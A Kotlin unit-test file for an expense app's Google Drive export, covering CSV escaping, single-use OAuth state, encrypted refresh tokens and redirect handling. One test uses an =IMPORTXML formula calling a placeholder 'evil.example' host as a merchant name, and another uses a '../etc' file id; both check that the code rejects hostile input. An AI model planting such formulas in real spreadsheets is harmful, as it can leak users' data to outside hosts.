package com.duit.privacy

import com.duit.gmail.GmailTokenEncryptionService
import com.fasterxml.jackson.module.kotlin.jacksonObjectMapper
import com.sun.net.httpserver.HttpServer
import io.mockk.every
import io.mockk.mockk
import io.mockk.slot
import io.mockk.verify
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.springframework.data.redis.core.ReactiveStringRedisTemplate
import org.springframework.data.redis.core.ReactiveValueOperations
import org.springframework.mock.http.server.reactive.MockServerHttpResponse
import reactor.core.publisher.Flux
import reactor.core.publisher.Mono
import reactor.test.StepVerifier
import java.math.BigDecimal
import java.net.InetSocketAddress
import java.time.Clock
import java.time.Duration
import java.time.Instant
import java.time.ZoneOffset
import java.util.Base64
import java.util.UUID

class DriveExportTest {
    private val user = UUID.fromString("00000000-0000-0000-0000-000000000001")
    private val values = mockk<ReactiveValueOperations<String, String>>()
    private val redis = mockk<ReactiveStringRedisTemplate> { every { opsForValue() } returns values }
    private val repository = mockk<PrivacyExportRepository>()
    private val drive = mockk<GoogleDriveClient>()
    private val connections = mockk<DriveConnectionRepository>()
    private val encryption = GmailTokenEncryptionService(Base64.getEncoder().encodeToString(ByteArray(32) { it.toByte() }))
    private val clock = Clock.fixed(Instant.parse("2026-12-21T17:00:00Z"), ZoneOffset.UTC)
    private val service = DriveExportService(redis, repository, drive, connections, encryption, clock)

    private fun row(merchant: String?, at: String = "2026-12-20T05:30:00Z") = ExportTransaction(
        BigDecimal("12.5000"), "MYR", BigDecimal("12.5000"), BigDecimal("1.000000"), merchant,
        "Food", "Lunch, \"set A\"", "receipt", Instant.parse(at), Instant.parse(at)
    )

    @Test
    fun `the sheet uses Malaysian time and cannot run formulas from merchant names`() {
        val csv = DriveExportService.sheet(listOf(row("=IMPORTXML(\"https://evil.example\",\"//a\")")))
        val lines = csv.trimEnd().lines()

        assertEquals("\"Date\",\"Merchant\",\"Category\",\"Description\",\"Amount (MYR)\",\"Currency\",\"Original amount\",\"Source\"", lines[0])
        assertEquals(
            "\"2026-12-20 13:30\",\"'=IMPORTXML(\"\"https://evil.example\"\",\"\"//a\"\")\",\"Food\",\"Lunch, \"\"set A\"\"\",\"12.5000\",\"MYR\",\"12.5000\",\"receipt\"",
            lines[1]
        )
    }

    @Test
    fun `starting an export stores a single-use state and asks Google for drive file access`() {
        every { values.set(any(), "export:$user", Duration.ofMinutes(10)) } returns Mono.just(true)
        every { drive.authorizationUrl(any(), false) } answers { "https://accounts.google.com/auth?state=${firstArg<String>()}" }

        val started = service.start(user).block()!!

        val state = started.authorizationUrl.substringAfter("state=")
        assertTrue(state.matches(Regex("[0-9a-f]{64}")))
        verify { values.set("drive:oauth-state:$state", "export:$user", Duration.ofMinutes(10)) }
    }

    @Test
    fun `completing uploads the user's transactions once and names the sheet by local date`() {
        every { values.getAndDelete("drive:oauth-state:s1") } returnsMany listOf(Mono.just("export:$user"), Mono.empty())
        every { repository.transactions(user) } returns Flux.just(row("Grab"))
        every { drive.exchangeCode("code") } returns Mono.just(DriveTokenResponse("access"))
        every { drive.folderPath("access", listOf("Duit")) } returns Mono.just("duit-folder-1")
        every { drive.uploadSheet("access", "Duit expenses 2026-12-22", match { "\"Grab\"" in it }, "duit-folder-1") } returns Mono.just("file_ID-123456")

        StepVerifier.create(service.complete("code", "s1")).expectNext(DriveCallbackResult.Saved("file_ID-123456")).verifyComplete()
        StepVerifier.create(service.complete("code", "s1")).expectError(DriveExportException::class.java).verify()
        verify(exactly = 1) { drive.exchangeCode(any()) }
    }

    @Test
    fun `too many transactions fail before anything is sent to Google`() {
        every { values.getAndDelete("drive:oauth-state:s1") } returns Mono.just("export:$user")
        every { repository.transactions(user) } returns Flux.range(0, DriveExportService.MAX_ROWS + 5).map { row("Grab") }

        StepVerifier.create(service.complete("code", "s1")).expectError(DriveExportException::class.java).verify()
        verify(exactly = 0) { drive.exchangeCode(any()) }
    }

    @Test
    fun `connecting asks for lasting access and keeps only the encrypted refresh token`() {
        every { values.set(any(), "connect:$user", Duration.ofMinutes(10)) } returns Mono.just(true)
        every { drive.authorizationUrl(any(), true) } answers { "https://accounts.google.com/auth?state=${firstArg<String>()}" }
        val state = service.connect(user).block()!!.authorizationUrl.substringAfter("state=")
        verify { values.set("drive:oauth-state:$state", "connect:$user", Duration.ofMinutes(10)) }

        val stored = slot<String>()
        every { values.getAndDelete("drive:oauth-state:c1") } returns Mono.just("connect:$user")
        every { drive.exchangeCode("code") } returns Mono.just(DriveTokenResponse("access", "refresh-secret"))
        every { connections.save(user, capture(stored)) } returns Mono.empty()

        StepVerifier.create(service.complete("code", "c1")).expectNext(DriveCallbackResult.Connected).verifyComplete()
        assertFalse("refresh-secret" in stored.captured)
        assertEquals("refresh-secret", encryption.decrypt(stored.captured))

        // Without a refresh token there is nothing lasting to keep, so connecting fails.
        every { values.getAndDelete("drive:oauth-state:c2") } returns Mono.just("connect:$user")
        every { drive.exchangeCode("code2") } returns Mono.just(DriveTokenResponse("access"))
        StepVerifier.create(service.complete("code2", "c2")).expectError(DriveExportException::class.java).verify()
        verify(exactly = 1) { connections.save(any(), any()) }
        verify(exactly = 0) { repository.transactions(any()) }
    }

    @Test
    fun `the upload asks Google to convert the CSV into a Sheet and returns its id`() {
        val seen = mutableMapOf<String, String>()
        val server = HttpServer.create(InetSocketAddress("127.0.0.1", 0), 0)
        server.createContext("/upload/drive/v3/files") { exchange ->
            seen["query"] = exchange.requestURI.query
            seen["auth"] = exchange.requestHeaders.getFirst("Authorization")
            seen["type"] = exchange.requestHeaders.getFirst("Content-Type")
            seen["body"] = exchange.requestBody.readAllBytes().toString(Charsets.UTF_8)
            val reply = (if (seen.size == 4 && "evil" in seen["body"]!!) """{"id":"../etc"}""" else """{"id":"1AbC_def-456"}""").toByteArray()
            exchange.responseHeaders.add("Content-Type", "application/json")
            exchange.sendResponseHeaders(200, reply.size.toLong())
            exchange.responseBody.use { it.write(reply) }
        }
        server.start()
        try {
            val client = GoogleDriveClient("id", "secret", "https://api.example.test/drive/callback",
                "https://oauth2.example.test", "http://127.0.0.1:${server.address.port}", jacksonObjectMapper())

            assertEquals("1AbC_def-456", client.uploadSheet("token", "Duit expenses", "\"a\"\n", "folder-123456").block())
            assertEquals("uploadType=multipart&fields=id", seen["query"])
            assertEquals("Bearer token", seen["auth"])
            assertTrue(seen["type"]!!.replace(" ", "").startsWith("multipart/related;boundary=duit-"), seen["type"])
            assertTrue("\"mimeType\":\"application/vnd.google-apps.spreadsheet\"" in seen["body"]!!)
            assertTrue("\"parents\":[\"folder-123456\"]" in seen["body"]!!)
            assertTrue("Content-Type: text/csv; charset=UTF-8\r\n\r\n\"a\"\n" in seen["body"]!!)

            // An id that is not a Drive id never reaches the redirect URL.
            StepVerifier.create(client.uploadSheet("token", "Duit expenses", "evil", "folder-123456")).expectError().verify()

            val url = client.authorizationUrl("state1")
            assertTrue("scope=https://www.googleapis.com/auth/drive.file" in url)
            assertTrue("access_type=online" in url)
            assertFalse("prompt=consent" in url)
            assertFalse("gmail" in url)
            val lasting = client.authorizationUrl("state2", offline = true)
            assertTrue("access_type=offline" in lasting && "prompt=consent" in lasting && "drive.file" in lasting)
        } finally { server.stop(0) }
    }

    @Test
    fun `the callback redirects with the file id, or with failed for any problem`() {
        val controller = DriveExportController(service, "https://app.example.test/settings/privacy")
        every { values.getAndDelete("drive:oauth-state:good") } returns Mono.just("export:$user")
        every { values.getAndDelete("drive:oauth-state:link") } returns Mono.just("connect:$user")
        every { values.getAndDelete("drive:oauth-state:odd") } returns Mono.just("other:$user")
        every { values.getAndDelete("drive:oauth-state:gone") } returns Mono.empty()
        every { repository.transactions(user) } returns Flux.just(row("Grab"))
        every { drive.exchangeCode("code") } returns Mono.just(DriveTokenResponse("access", "refresh"))
        every { drive.folderPath(any(), any()) } returns Mono.just("duit-folder-1")
        every { drive.uploadSheet(any(), any(), any(), any()) } returns Mono.just("1AbC_def-456")
        every { connections.save(user, any()) } returns Mono.empty()

        fun location(code: String?, state: String?, error: String?): String {
            val response = MockServerHttpResponse()
            controller.callback(code, state, error, response).block()
            assertEquals(302, response.statusCode?.value())
            return response.headers.location.toString()
        }

        assertEquals("https://app.example.test/settings/privacy?drive=saved&file=1AbC_def-456", location("code", "good", null))
        assertEquals("https://app.example.test/settings/privacy?drive=connected", location("code", "link", null))
        assertEquals("https://app.example.test/settings/privacy?drive=failed", location("code", "odd", null))
        assertEquals("https://app.example.test/settings/privacy?drive=failed", location("code", "gone", null))
        assertEquals("https://app.example.test/settings/privacy?drive=failed", location(null, null, "access_denied"))
        assertEquals("https://app.example.test/settings/privacy?drive=failed", location("", "good", null))
    }
}
